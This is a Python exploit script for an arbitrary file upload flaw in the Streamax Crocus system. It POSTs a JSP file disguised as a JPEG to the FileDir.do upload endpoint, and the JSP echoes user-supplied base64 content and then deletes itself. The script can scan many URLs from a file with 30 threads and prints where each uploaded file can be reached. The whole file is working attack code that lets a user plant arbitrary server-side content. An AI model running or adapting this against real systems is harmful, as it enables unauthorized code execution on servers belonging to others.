import argparse
import base64
import re

import requests,warnings
from multiprocessing.dummy import Pool
import textwrap
import urllib3
from fontTools.varLib.models import nonNone
from urllib3.exceptions import InsecureRequestWarning

requests.packages.urllib3.disable_warnings()




def main():
    # 关闭警告
    urllib3.disable_warnings(InsecureRequestWarning)
    warnings.filterwarnings("ignore")

    banner = r"""
             __   .__             .__ 
            |__|  |__|    ______  |__|
            |  |  |  |   /  ___/  |  |
            |  |  |  |   \___ \   |  |
        /\__|  |  |__|  /____  >  |__|
        \______|             \/       

            """
    print(banner)

    parser = argparse.ArgumentParser(description='锐明技术Crocus系统 Upload存在任意文件上传',
                                     formatter_class=argparse.RawDescriptionHelpFormatter,
                                     epilog=textwrap.dedent("实例：python3 1.py -u http://www.baidu.com"))
    parser.add_argument("-u", "--url", dest="url", help="请输入待检测的URL")
    parser.add_argument("-f", "--file", dest="file", help="请输入一行一个URL的文件地址")
    parser.add_argument("-c", "--content", dest="content", help="请输入上传的内容")

    args = parser.parse_args()


    urls = []  # 空列表，接收文件中的url

    if args.url:
        if args.content:
            check(update(args.url),args.content)
        else:
            check(update(args.url))
    elif args.file:              #批量检测入口
        try:
            with open(args.file, 'r+') as f:
                for i in f:
                    i = i.strip()
                    urls.append(update(i))
            pool = Pool(30)
            pool.map(check, urls)
        except Exception as e:
            print(e)
    else:
        print('请输入参数')


#处理没有协议头的url
def update(domain):
    if 'http' in domain:
        return domain
    else:
        return f'http://{domain}'

#用于检测漏洞
def check(domain,content=None):
    url = f'{domain}/FileDir.do?Action=Upload'
    if content is None:
        content = 'ZTE2NTQyMTExMGJhMDMwOTlhMWMwMzkzMzczYzViNDM='
    con = base64.b64encode(content.encode('utf-8')).decode('utf-8')

    # 请求头
    headers = {
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.524.126 Safari/537.36",
        "Connection": "close"
    }

    # 文件内容
    file_content = f'''<%

    out.println(new String(new sun.misc.BASE64Decoder().decodeBuffer("{con}")));

    new java.io.File(application.getRealPath(request.getServletPath())).delete();

    %>'''

    # 使用requests的files参数自动处理multipart/form-data
    files = {
        'file': ('test.jsp', file_content, 'image/jpeg')
    }

    try:
        response = requests.post(url, headers=headers, files=files,verify=False, timeout=5)
        context = response.text
        # 最直接的方法
        match = re.search(r'"FileName":"([^"]+)"', context)

        # print(response.status_code,context)
        if 'FileName' in context  and response.status_code == 200:
            file_name = match.group(1)
            print(f'[+] 存在漏洞,请访问： {domain}/Plugin/FileManage/Temp/{file_name}')
        else:
            print(f'[-] {domain} 不存在漏洞')
    except Exception as e:
        print(f'[!] {domain} 检测出现错误')



if __name__ == '__main__':
    main()